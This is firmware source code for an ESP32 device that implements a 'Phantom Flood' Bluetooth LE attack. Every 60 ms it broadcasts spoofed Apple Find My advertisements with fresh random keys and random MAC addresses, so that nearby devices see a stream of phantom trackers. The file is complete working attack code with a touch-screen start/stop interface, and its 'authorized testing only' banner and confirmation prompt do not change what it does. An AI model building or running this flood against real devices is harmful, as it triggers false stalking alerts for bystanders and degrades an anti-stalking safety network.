// AWOKxDAG — Phantom Flood (compiled as part of the sketch; see awok_common.h)
//
// Hybrid port of HaleHound-CYD v3.5.5 `bluetooth_attacks.cpp` PhantomFlood
// namespace (MIT, Jesse C. Hale) reimplemented on NimBLE for the Dual C5.
// Broadcasts Apple Find My Offline Finding advertisements with fresh random
// 28-byte public keys, so each key looks like a unique tracker. Active RF
// testing only; requires the NimBLE Broadcaster role with legacy advertising.

#if (CONFIG_BT_NIMBLE_ROLE_BROADCASTER && !CONFIG_BT_NIMBLE_EXT_ADV && \
     !defined(AWOK_HEADLESS))
#define AWOK_PHANTOM_SUPPORTED 1
#else
#define AWOK_PHANTOM_SUPPORTED 0
#endif

constexpr uint32_t kPhantomCycleMs = 60;
constexpr uint32_t kPhantomRedrawMs = 400;

uint32_t phantomFramesSent = 0;
uint32_t phantomFailures = 0;
uint32_t phantomStartMs = 0;
uint32_t phantomLastCycleMs = 0;
uint32_t phantomLastDrawMs = 0;
uint32_t phantomRateWindowStartMs = 0;
uint32_t phantomRateWindowCount = 0;
uint16_t phantomRate = 0;
uint8_t phantomLastMac[3] = {0};
uint8_t phantomLastKey[3] = {0};

#if AWOK_PHANTOM_SUPPORTED

static void phantomBuildPayload(uint8_t mac[6], uint8_t payload[31]) {
  uint8_t pk[28];
  esp_fill_random(pk, sizeof(pk));
  memcpy(mac, pk, 6);
  // NimBLE stores BLE addresses LSB-first (val[5] is the first octet printed),
  // so mark the MSB octet as a static random address (top two bits = 0b11).
  mac[5] = static_cast<uint8_t>((mac[5] & 0x3F) | 0xC0);
  payload[0] = 0x1E;  // AD length (30 bytes follow)
  payload[1] = 0xFF;  // Manufacturer specific data
  payload[2] = 0x4C;  // Apple Inc (low byte)
  payload[3] = 0x00;  // Apple Inc (high byte)
  payload[4] = 0x12;  // Find My OF type
  payload[5] = 0x19;  // OF data length (25 bytes)
  payload[6] = 0x00;  // status byte (maintained, full battery)
  memcpy(&payload[7], &pk[6], 22);
  payload[29] = static_cast<uint8_t>(pk[0] >> 6);  // hint
  payload[30] = 0x00;                             // padding
}

static void phantomEmit() {
  NimBLEAdvertising* adv = NimBLEDevice::getAdvertising();
  if (!adv) return;
  uint8_t mac[6];
  uint8_t payload[31];
  phantomBuildPayload(mac, payload);

  if (adv->isAdvertising()) adv->stop();
  adv->clearData();
  NimBLEDevice::setOwnAddr(mac);
  NimBLEDevice::setOwnAddrType(BLE_OWN_ADDR_RANDOM);
  adv->setConnectableMode(BLE_GAP_CONN_MODE_NON);
  adv->setDiscoverableMode(BLE_GAP_DISC_MODE_NON);
  adv->setMinInterval(0x20);
  adv->setMaxInterval(0x20);
  NimBLEAdvertisementData data;
  if (!data.addData(payload, 31) || !adv->setAdvertisementData(data)) {
    ++phantomFailures;
    return;
  }
  if (adv->start(0)) {
    ++phantomFramesSent;
    ++phantomRateWindowCount;
    phantomLastMac[0] = mac[0];
    phantomLastMac[1] = mac[1];
    phantomLastMac[2] = mac[2];
    phantomLastKey[0] = payload[7];
    phantomLastKey[1] = payload[8];
    phantomLastKey[2] = payload[9];
  } else {
    ++phantomFailures;
  }
}
#endif

void drawPhantomFlood() {
  currentView = View::kPhantomFlood;
  display.fillScreen(kBackground);
#if !AWOK_PHANTOM_SUPPORTED
  drawHeader("PHANTOM FLOOD", "not available on this build");
  display.setTextSize(1);
  display.setTextColor(kWarn, kBackground);
  display.setCursor(scaleX(8), scaleY(64));
  display.print("Phantom Flood needs BLE Broadcaster.");
  display.setTextColor(kMuted, kBackground);
  display.setCursor(scaleX(8), scaleY(84));
#ifdef AWOK_HEADLESS
  display.print("Bridge BLE hosts the phone link.");
  display.setCursor(scaleX(8), scaleY(98));
  display.print("Use the screen unit for BLE flood.");
#else
  display.print("NimBLE broadcaster role is off.");
  display.setCursor(scaleX(8), scaleY(98));
  display.print("Rebuild with broadcaster enabled.");
#endif
  drawConfirmBanner();
  drawFooter("Back", "Home");
  return;
#else
  drawHeader("PHANTOM FLOOD", "Find My OF random-key flood");
  display.setTextSize(2);
  display.setTextColor(phantomFloodActive ? kBad : kMuted, kBackground);
  display.setCursor(scaleX(8), scaleY(52));
  display.print(phantomFloodActive ? "FLOODING" : "IDLE");

  display.setTextSize(1);
  display.setTextColor(kForeground, kBackground);
  display.setCursor(scaleX(6), scaleY(92));
  display.printf("Phantoms: %lu  (%u/s)",
                 static_cast<unsigned long>(phantomFramesSent), phantomRate);
  display.setCursor(scaleX(6), scaleY(106));
  display.printf("Failures: %lu", static_cast<unsigned long>(phantomFailures));
  display.setCursor(scaleX(6), scaleY(120));
  display.printf("Last MAC: %02X:%02X:%02X", phantomLastMac[0], phantomLastMac[1],
                 phantomLastMac[2]);
  display.setCursor(scaleX(6), scaleY(134));
  display.printf("Last key: %02X%02X%02X...", phantomLastKey[0],
                 phantomLastKey[1], phantomLastKey[2]);
  display.setTextColor(kMuted, kBackground);
  display.setCursor(scaleX(6), scaleY(152));
  display.print("Apple Find My (0x004C/0x12) adverts with");
  display.setCursor(scaleX(6), scaleY(164));
  display.print("fresh random 28-byte public keys. Each");
  display.setCursor(scaleX(6), scaleY(176));
  display.print("key appears as a new tracker nearby.");
  display.setTextColor(kBad, kBackground);
  display.setCursor(scaleX(6), scaleY(196));
  display.print("Authorized testing only.");
  display.setTextColor(kMuted, kBackground);
  display.setCursor(scaleX(6), scaleY(214));
  display.printf("Cycle: %lu ms | 31 B legacy advert",
                 static_cast<unsigned long>(kPhantomCycleMs));
  drawConfirmBanner();
  drawFooter("Back", phantomFloodActive ? "Stop" : "Start");
#endif
}

void startPhantomFlood() {
  if (!confirmActiveTest("Phantom Flood")) {
    phantomFloodActive = false;
    drawPhantomFlood();
    return;
  }
#if !AWOK_PHANTOM_SUPPORTED
  phantomFloodActive = false;
  Serial.println("[phantom] unsupported on this build");
  drawPhantomFlood();
  return;
#else
  if (!stopActiveTools()) return;
  if (!ensureBleReady(false)) {
    phantomFloodActive = false;
    drawPhantomFlood();
    return;
  }
  phantomFramesSent = 0;
  phantomFailures = 0;
  phantomRate = 0;
  phantomStartMs = millis();
  phantomLastCycleMs = 0;
  phantomLastDrawMs = millis();
  phantomRateWindowStartMs = millis();
  phantomRateWindowCount = 0;
  signalMonitorActive = false;
  phantomFloodActive = true;
  recordFirmwareAudit("active_test", "phantom_flood_start", "success",
                      "Find My OF random-key flood");
  Serial.println("[phantom] started");
  drawPhantomFlood();
  phantomEmit();
  phantomLastCycleMs = millis();
#endif
}

void stopPhantomFlood() {
  if (!phantomFloodActive) return;
  phantomFloodActive = false;
#if AWOK_PHANTOM_SUPPORTED
  if (NimBLEDevice::isInitialized()) {
    NimBLEAdvertising* adv = NimBLEDevice::getAdvertising();
    if (adv) {
      adv->stop();
      adv->clearData();
    }
  }
  recordFirmwareAudit("active_test", "phantom_flood_stop", "success",
                      "frames=" + String(phantomFramesSent));
  Serial.printf("[phantom] stopped; %lu advert(s)\n",
                static_cast<unsigned long>(phantomFramesSent));
  releaseBleMemory();
#endif
}

void updatePhantomFlood() {
  if (!phantomFloodActive || currentView != View::kPhantomFlood) return;
#if AWOK_PHANTOM_SUPPORTED
  const uint32_t now = millis();
  if (now - phantomLastCycleMs >= kPhantomCycleMs) {
    phantomLastCycleMs = now;
    phantomEmit();
  }
  if (now - phantomRateWindowStartMs >= 1000) {
    phantomRate = static_cast<uint16_t>(phantomRateWindowCount);
    phantomRateWindowCount = 0;
    phantomRateWindowStartMs = now;
  }
  if (now - phantomLastDrawMs >= kPhantomRedrawMs) {
    phantomLastDrawMs = now;
    drawPhantomFlood();
  }
#endif
}

void handlePhantomFloodTouch(int x, int y) {
#if !AWOK_PHANTOM_SUPPORTED
  if (x < kDesignWidth / 2) drawAttacksMenu();
  else drawHome();
  return;
#else
  if (x < kDesignWidth / 2) {
    stopPhantomFlood();
    drawAttacksMenu();
  } else if (phantomFloodActive) {
    stopPhantomFlood();
    drawPhantomFlood();
  } else {
    startPhantomFlood();
  }
#endif
}
